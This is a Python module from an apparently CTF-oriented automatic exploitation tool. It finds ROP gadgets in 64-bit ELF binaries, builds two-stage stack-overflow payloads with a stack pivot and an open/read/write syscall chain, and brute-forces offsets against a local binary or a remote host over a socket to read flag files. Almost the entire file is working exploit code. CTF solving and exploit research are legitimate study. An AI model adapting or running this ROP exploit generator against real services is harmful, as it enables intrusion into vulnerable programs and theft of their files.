from __future__ import annotations

import json
import struct
from dataclasses import dataclass, field
from pathlib import Path

from triage_web import tmpstore
from triage_web.autopwn.runner import extract_flags, run_script, target_kind
from triage_web.autopwn.strat_smc import _phdrs

CHAIN_OFF = 0x40
BUF_OFF = 0x240
BUF_SIZE = 0x80
BLOB_SIZE = 0x2C0
STAGE1_READ = BLOB_SIZE
OFFSET_MIN = 8
OFFSET_MAX = 120
OFFSET_STEP = 8
FNAMES = ("flag.txt", "flag", "/flag", "/flag.txt")
_GADGET_PATTERNS = {
    "syscall_ret": b"\x0f\x05\xc3",
    "pop_rdi": b"\x5f\xc3",
    "pop_rsi": b"\x5e\xc3",
    "pop_rdx": b"\x5a\xc3",
    "pop_rax": b"\x58\xc3",
    "pop_rsp": b"\x5c\xc3",
    "leave": b"\xc9\xc3",
    "syscall": b"\x0f\x05",
    "xor_rax_rdi": b"\x48\x31\xf8\xc3",
}
_WRAPPER_MOV = b"\x48\x89\xf8"
_WRAPPER_WINDOW = 32
_DEFAULT_PATTERN = r"flag\{[^}\n]{4,190}\}"


@dataclass
class RopSyscallResult:
    ok: bool = False
    flag: str | None = None
    reason: str = ""
    log: list[str] = field(default_factory=list)
    gadgets: dict[str, int] = field(default_factory=dict)
    chain_path: str = ""


def _exec_loads(phdrs: list[dict]) -> list[dict]:
    return [p for p in phdrs if p["type"] == 1 and p["flags"] & 1]


def _scan_gadgets(raw: bytes) -> dict[str, int]:
    out: dict[str, int] = {}
    for seg in _exec_loads(_phdrs(raw)):
        data = raw[seg["offset"] : seg["offset"] + seg["filesz"]]
        for name, pat in _GADGET_PATTERNS.items():
            if name not in out:
                idx = data.find(pat)
                if idx != -1:
                    out[name] = seg["vaddr"] + idx
    return out


def _find_wrapper(raw: bytes) -> int | None:
    for seg in _exec_loads(_phdrs(raw)):
        data = raw[seg["offset"] : seg["offset"] + seg["filesz"]]
        pos = data.find(_GADGET_PATTERNS["syscall_ret"])
        while pos != -1:
            look = data[max(0, pos - _WRAPPER_WINDOW) : pos]
            k = look.find(_WRAPPER_MOV)
            if k != -1:
                return seg["vaddr"] + max(0, pos - _WRAPPER_WINDOW) + k
            pos = data.find(_GADGET_PATTERNS["syscall_ret"], pos + 1)
    return None


def _has_raw_syscalls(path: str | Path) -> bool:
    try:
        raw = Path(path).read_bytes()
    except OSError:
        return False
    execs = _exec_loads(_phdrs(raw))
    return any(b"\x0f\x05" in raw[p["offset"] : p["offset"] + p["filesz"]] for p in execs)


def _stage_page(phdrs: list[dict]) -> int | None:
    for seg in phdrs:
        if seg["type"] != 1 or not seg["flags"] & 2:
            continue
        end = seg["vaddr"] + seg["memsz"]
        page_end = (end + 0xFFF) & ~0xFFF
        if page_end - end >= BLOB_SIZE:
            return page_end - BLOB_SIZE
    return None


def _qwords(mode: str, gad: dict[str, int], bss1: int) -> list[int]:
    g = gad
    buf = bss1 + BUF_OFF
    if mode == "exact":
        q = [g["pop_rax"], 2, g["pop_rdi"], bss1, g["pop_rsi"], 0, g["pop_rdx"], 0, g["syscall_ret"]]
        for fd in (3, 4):
            q += [g["pop_rax"], 0, g["pop_rdi"], fd, g["pop_rsi"], buf, g["pop_rdx"], BUF_SIZE, g["syscall_ret"]]
            q += [g["pop_rax"], 1, g["pop_rdi"], 1, g["pop_rsi"], buf, g["pop_rdx"], BUF_SIZE, g["syscall_ret"]]
        q += [g["pop_rax"], 60, g["pop_rdi"], 0, g["syscall_ret"]]
    elif mode == "wrap_eof":
        x = g["xor_rax_rdi"]
        q = [g["pop_rdi"], 2, g["pop_rsi"], bss1, g["pop_rdx"], 0, g["wrap"], g["pop_rdi"], 3, x]
        for fd in (3, 4):
            q += [g["pop_rdi"], fd, g["pop_rsi"], buf, g["pop_rdx"], BUF_SIZE, g["syscall_ret"]]
            q += [g["pop_rdi"], 0, g["pop_rsi"], 0, g["pop_rdx"], buf, g["wrap"]]
            q += [g["pop_rdi"], 1, x]
            q += [g["pop_rdi"], 1, g["pop_rsi"], buf, g["pop_rdx"], BUF_SIZE, g["syscall_ret"]]
        q += [g["pop_rdi"], 1, x, g["pop_rdi"], 60, x, g["syscall_ret"]]
    else:
        q = [g["pop_rdi"], 2, g["pop_rsi"], bss1, g["pop_rdx"], 0, g["wrap"]]
        for fd in (3, 4):
            q += [g["pop_rdi"], 0, g["pop_rsi"], fd, g["pop_rdx"], buf, g["wrap"]]
            q += [g["pop_rdi"], 1, g["pop_rsi"], 1, g["pop_rdx"], buf, g["wrap"]]
        q += [g["pop_rdi"], 60, g["pop_rsi"], 0, g["wrap"]]
    return q


def _stage1(mode: str, gad: dict[str, int], offset: int, bss1: int) -> bytes:
    g = gad
    chain = bss1 + CHAIN_OFF
    if mode == "exact":
        q = [g["pop_rax"], 0, g["pop_rdi"], 0, g["pop_rsi"], bss1, g["pop_rdx"], STAGE1_READ, g["syscall_ret"]]
    else:
        q = [g["pop_rdi"], 0, g["pop_rsi"], 0, g["pop_rdx"], bss1, g["wrap"]]
    if "pop_rsp" in g:
        q += [g["pop_rsp"], chain]
        rbp_val = 0
    else:
        q += [g["leave"]]
        rbp_val = chain - 8
    return b"A" * (offset - 8) + rbp_val.to_bytes(8, "little") + b"".join(v.to_bytes(8, "little") for v in q)


def _stage2(mode: str, gad: dict[str, int], fname: str, bss1: int) -> bytes:
    blob = fname.encode()[: CHAIN_OFF - 1].ljust(CHAIN_OFF, b"\x00")
    blob += b"".join(v.to_bytes(8, "little") for v in _qwords(mode, gad, bss1))
    return blob.ljust(BLOB_SIZE, b"\x00")


def _modes(gad: dict[str, int]) -> list[str]:
    out = []
    if {"pop_rdi", "pop_rsi", "pop_rdx", "syscall_ret", "wrap", "xor_rax_rdi"} <= gad.keys():
        out.append("wrap_eof")
    if {"pop_rax", "syscall_ret", "pop_rdi", "pop_rsi", "pop_rdx"} <= gad.keys():
        out.append("exact")
    if {"pop_rdi", "pop_rsi", "pop_rdx", "wrap"} <= gad.keys():
        out.append("wrap")
    return out


def _pivot(gad: dict[str, int]) -> str | None:
    if "pop_rsp" in gad:
        return "pop_rsp"
    if "leave" in gad:
        return "leave"
    return None


_SCRIPT_IMPORTS = "import json, os, re, subprocess, sys, tempfile, time"

_SCRIPT_BODY = """
CHAIN_OFF = 0x40
BUF_OFF = 0x240
BUF_SIZE = 0x80
BLOB_SIZE = 0x2c0


def p64(v):
    return v.to_bytes(8, "little")


def qwords(mode):
    g = GADGETS
    buf = BSS1 + BUF_OFF
    if mode == "exact":
        q = [g["pop_rax"], 2, g["pop_rdi"], BSS1, g["pop_rsi"], 0, g["pop_rdx"], 0, g["syscall_ret"]]
        for fd in (3, 4):
            q += [g["pop_rax"], 0, g["pop_rdi"], fd, g["pop_rsi"], buf, g["pop_rdx"], BUF_SIZE, g["syscall_ret"]]
            q += [g["pop_rax"], 1, g["pop_rdi"], 1, g["pop_rsi"], buf, g["pop_rdx"], BUF_SIZE, g["syscall_ret"]]
        q += [g["pop_rax"], 60, g["pop_rdi"], 0, g["syscall_ret"]]
    elif mode == "wrap_eof":
        x = g["xor_rax_rdi"]
        q = [g["pop_rdi"], 2, g["pop_rsi"], BSS1, g["pop_rdx"], 0, g["wrap"], g["pop_rdi"], 3, x]
        for fd in (3, 4):
            q += [g["pop_rdi"], fd, g["pop_rsi"], buf, g["pop_rdx"], BUF_SIZE, g["syscall_ret"]]
            q += [g["pop_rdi"], 0, g["pop_rsi"], 0, g["pop_rdx"], buf, g["wrap"]]
            q += [g["pop_rdi"], 1, x]
            q += [g["pop_rdi"], 1, g["pop_rsi"], buf, g["pop_rdx"], BUF_SIZE, g["syscall_ret"]]
        q += [g["pop_rdi"], 1, x, g["pop_rdi"], 60, x, g["syscall_ret"]]
    else:
        q = [g["pop_rdi"], 2, g["pop_rsi"], BSS1, g["pop_rdx"], 0, g["wrap"]]
        for fd in (3, 4):
            q += [g["pop_rdi"], 0, g["pop_rsi"], fd, g["pop_rdx"], buf, g["wrap"]]
            q += [g["pop_rdi"], 1, g["pop_rsi"], 1, g["pop_rdx"], buf, g["wrap"]]
        q += [g["pop_rdi"], 60, g["pop_rsi"], 0, g["wrap"]]
    return q


def stage1(mode, off):
    g = GADGETS
    chain = BSS1 + CHAIN_OFF
    if mode == "exact":
        q = [g["pop_rax"], 0, g["pop_rdi"], 0, g["pop_rsi"], BSS1, g["pop_rdx"], BLOB_SIZE, g["syscall_ret"]]
    else:
        q = [g["pop_rdi"], 0, g["pop_rsi"], 0, g["pop_rdx"], BSS1, g["wrap"]]
    if "pop_rsp" in g:
        q += [g["pop_rsp"], chain]
        rbp_val = 0
    else:
        q += [g["leave"]]
        rbp_val = chain - 8
    return b"A" * (off - 8) + p64(rbp_val) + b"".join(p64(v) for v in q)


def stage2(mode, fname):
    blob = fname.encode()[: CHAIN_OFF - 1].ljust(CHAIN_OFF, b"\\x00")
    blob += b"".join(p64(v) for v in qwords(mode))
    return blob.ljust(BLOB_SIZE, b"\\x00")


def attempt(payload, blob):
    out_path = OUT
    proc = subprocess.Popen(
        [EXE],
        stdin=subprocess.PIPE,
        stdout=open(out_path, "wb"),
        stderr=subprocess.STDOUT,
        cwd=WORK,
    )
    try:
        time.sleep(0.3)
        try:
            proc.stdin.write(payload)
            proc.stdin.flush()
        except OSError:
            pass
        time.sleep(0.3)
        try:
            proc.stdin.write(blob)
            proc.stdin.flush()
            proc.stdin.close()
        except OSError:
            pass
        try:
            proc.wait(timeout=3.0)
        except subprocess.TimeoutExpired:
            pass
        try:
            proc.kill()
        except OSError:
            pass
        proc.wait()
        with open(out_path, "rb") as fh:
            return fh.read()
    finally:
        try:
            proc.kill()
        except OSError:
            pass


def run_all():
    if not os.access(EXE, os.X_OK):
        try:
            os.chmod(EXE, 0o755)
        except OSError:
            pass
    for mode in MODES:
        for fname in FNAMES:
            for off in OFFSETS:
                if time.monotonic() > DEADLINE:
                    return None
                out = attempt(stage1(mode, off), stage2(mode, fname))
                text = out.decode("utf-8", "replace")
                if text:
                    sys.stdout.write(text)
                    sys.stdout.flush()
                hit = re.search(PATTERN, text)
                if hit:
                    return {"mode": mode, "fname": fname, "offset": off, "flag": hit.group(0)}
    return None


hit = run_all()
if hit:
    sys.stdout.write("RSC-HIT " + json.dumps(hit) + "\\n")
else:
    sys.stdout.write("RSC-MISS\\n")
"""


def _build_script(
    exe: str, work: str, pattern: str, bss1: int, gad: dict[str, int], modes: list[str], budget: float
) -> str:
    head = [
        _SCRIPT_IMPORTS,
        f"EXE = {exe!r}",
        f"WORK = {work!r}",
        f"PATTERN = {pattern!r}",
        f"BSS1 = {bss1:#x}",
        f"GADGETS = { {k: gad[k] for k in sorted(gad)}!r}",
        f"MODES = {modes!r}",
        f"FNAMES = {list(FNAMES)!r}",
        f"OFFSETS = {list(range(OFFSET_MIN, OFFSET_MAX + 1, OFFSET_STEP))!r}",
        "OUT = tempfile.NamedTemporaryFile(prefix='rscout_', suffix='.bin', delete=False).name",
        f"DEADLINE = time.monotonic() + {max(5.0, budget - 10.0):.1f}",
    ]
    return "\n".join(head) + "\n" + _SCRIPT_BODY


_REMOTE_SCRIPT = r"""
import json, re, socket, sys, time

HOST = %(host)r
PORT = %(port)d
PATTERN = %(pattern)r
PAIRS = json.load(open(%(pairs_file)s, encoding="utf-8"))
DEADLINE = time.monotonic() + %(budget).1f

found = None
pair_idx = -1
for pair_idx, pair in enumerate(PAIRS):
    if found or time.monotonic() > DEADLINE:
        break
    try:
        with socket.create_connection((HOST, PORT), timeout=min(10.0, max(3.0, DEADLINE - time.monotonic()))) as s:
            s.settimeout(max(3.0, min(10.0, DEADLINE - time.monotonic())))
            s.sendall(bytes.fromhex(pair["stage1_hex"]))
            time.sleep(0.3)
            s.sendall(bytes.fromhex(pair["blob_hex"]))
            try:
                s.shutdown(socket.SHUT_WR)
            except OSError:
                pass
            chunks = []
            try:
                while True:
                    chunk = s.recv(65536)
                    if not chunk:
                        break
                    chunks.append(chunk)
            except (TimeoutError, socket.timeout):
                pass
            out = b"".join(chunks)
    except OSError as exc:
        print("RSC-ERR " + repr(exc), flush=True)
        continue
    m = re.search(PATTERN, out.decode("utf-8", "replace"))
    if m:
        found = m.group(0)
        break

if found:
    sys.stdout.write("RSC-FLAG " + found + "\\n")
    sys.stdout.write("RSC-IDX " + str(pair_idx) + "\\n")
else:
    sys.stdout.write("RSC-MISS\\n")
"""


def _build_remote_script(host: str, port: int, pattern: str, pairs_file: str, budget: float) -> str:
    return _REMOTE_SCRIPT % {
        "host": host,
        "port": port,
        "pattern": pattern,
        "pairs_file": repr(pairs_file),
        "budget": budget,
    }


def _dump_chain(meta: dict, stage1: bytes, blob: bytes) -> str:
    with tmpstore.new_tempfile(prefix="rop_syscall_", suffix=".json") as fh:
        fh.write(json.dumps({**meta, "stage1_hex": stage1.hex(), "blob_hex": blob.hex()}, indent=1).encode())
        return fh.name


def solve_rop_syscall(
    path: str,
    *,
    flag_pattern: str | None = None,
    remote: tuple[str, int] | None = None,
    server_cmd: str | None = None,
    timeout: float = 90.0,
) -> RopSyscallResult:
    res = RopSyscallResult()
    if target_kind(path) != "elf":
        res.reason = "not an ELF target"
        return res
    try:
        raw = Path(path).read_bytes()
    except OSError as exc:
        res.reason = f"unreadable target: {exc}"
        return res
    if raw[:4] != b"\x7fELF" or raw[4] != 2:
        res.reason = "not a 64-bit ELF"
        return res
    e_machine = struct.unpack_from("<H", raw, 0x12)[0]
    if e_machine != 62:
        res.reason = f"unsupported machine for syscall ROP: e_machine={e_machine}"
        return res
    phdrs = _phdrs(raw)
    if not _exec_loads(phdrs):
        res.reason = "no executable segment"
        return res
    res.gadgets = _scan_gadgets(raw)
    wrap = _find_wrapper(raw)
    if wrap is not None:
        res.gadgets["wrap"] = wrap
    res.log.append("gadgets: " + ", ".join(f"{k}@{v:#x}" for k, v in sorted(res.gadgets.items(), key=lambda kv: kv[1])))
    modes = _modes(res.gadgets)
    pivot = _pivot(res.gadgets)
    bss1 = _stage_page(phdrs)
    if not modes:
        res.reason = (
            "no open/read/write syscall chain: need pop rax;ret + syscall;ret or a mov rax,rdi syscall wrapper, "
            "plus pop rdi/rsi/rdx"
        )
        return res
    if pivot is None:
        res.reason = "syscall gadgets found but no stack pivot (pop rsp;ret or leave;ret)"
        return res
    if bss1 is None:
        res.reason = "no RW page tail free for the second-stage chain"
        return res
    res.log.append(f"mode={modes} pivot={pivot} stage2 page tail @ {bss1:#x}")

    pattern = flag_pattern or _DEFAULT_PATTERN
    combos = [(m, f, o) for m in modes for f in FNAMES for o in range(OFFSET_MIN, OFFSET_MAX + 1, OFFSET_STEP)]

    if remote is not None:
        host, port = remote
        pairs = [
            {
                "mode": mode,
                "fname": fname,
                "offset": off,
                "stage1_hex": _stage1(mode, res.gadgets, off, bss1).hex(),
                "blob_hex": _stage2(mode, res.gadgets, fname, bss1).hex(),
            }
            for mode, fname, off in combos
        ]
        script = ""
        with tmpstore.new_tempfile(prefix="rop_syscall_pairs_", suffix=".json") as fh:
            fh.write(json.dumps(pairs).encode())
            script = _build_remote_script(host, port, pattern, str(fh.name), timeout)
            proc = run_script(
                script,
                net="full" if not server_cmd else True,
                server_cmd=server_cmd,
                server_port=port if server_cmd else None,
                timeout=timeout,
            )
        out = proc.stdout + proc.stderr
        flags = extract_flags(out, flag_pattern)
        if flags:
            res.ok = True
            res.flag = flags[0]
            idx = 0
            for ln in out.decode("utf-8", "replace").splitlines():
                if ln.startswith("RSC-IDX "):
                    idx = int(ln.split()[1])
            chosen = pairs[min(idx, len(pairs) - 1)]
            res.chain_path = _dump_chain(
                {
                    "mode": chosen["mode"],
                    "fname": chosen["fname"],
                    "offset": chosen["offset"],
                    "pivot": pivot,
                    "bss1": bss1,
                    "remote": f"{host}:{port}" + (" (local sim)" if server_cmd else ""),
                },
                bytes.fromhex(chosen["stage1_hex"]),
                bytes.fromhex(chosen["blob_hex"]),
            )
            return res
        tail = out.decode("utf-8", "replace")[-300:]
        res.reason = f"remote: exhausted combos with no flag; output tail: {tail!r}"
        return res

    staged_dir = None
    try:
        from triage_web.autopwn.runner import stage_dummy_flag

        if not any((Path(path).parent / n).exists() for n in FNAMES):
            staged_dir = stage_dummy_flag(path, force=True)
            if staged_dir is not None:
                path = str(staged_dir / Path(path).name)
        exe = str(path)
        work = str(Path(path).resolve().parent)
        script = _build_script(exe, work, pattern, bss1, res.gadgets, modes, timeout)
        proc = run_script(script, timeout=timeout)
    finally:
        if staged_dir is not None:
            from triage_web import tmpstore as _ts

            _ts.discard(staged_dir)
    out = proc.stdout + proc.stderr
    flags = extract_flags(out, flag_pattern)
    hits = [ln for ln in out.decode("utf-8", "replace").splitlines() if ln.startswith("RSC-HIT ")]
    if flags:
        res.ok = True
        res.flag = flags[0]
        meta: dict = {"mode": modes[0], "pivot": pivot, "bss1": bss1}
        if hits:
            meta.update(json.loads(hits[-1][8:]))
        res.chain_path = _dump_chain(
            meta,
            _stage1(meta["mode"], res.gadgets, meta.get("offset", OFFSET_MIN), bss1),
            _stage2(meta["mode"], res.gadgets, meta.get("fname", FNAMES[0]), bss1),
        )
        return res
    tail = out.decode("utf-8", "replace")[-300:]
    if proc.timed_out:
        res.reason = f"local solve timed out after {timeout:.0f}s; output tail: {tail!r}"
    elif not proc.runnable:
        res.reason = f"solver script could not run: {proc.text[:200]}"
    else:
        res.reason = f"exhausted pivot/filename/offset combos locally with no flag; output tail: {tail!r}"
    return res
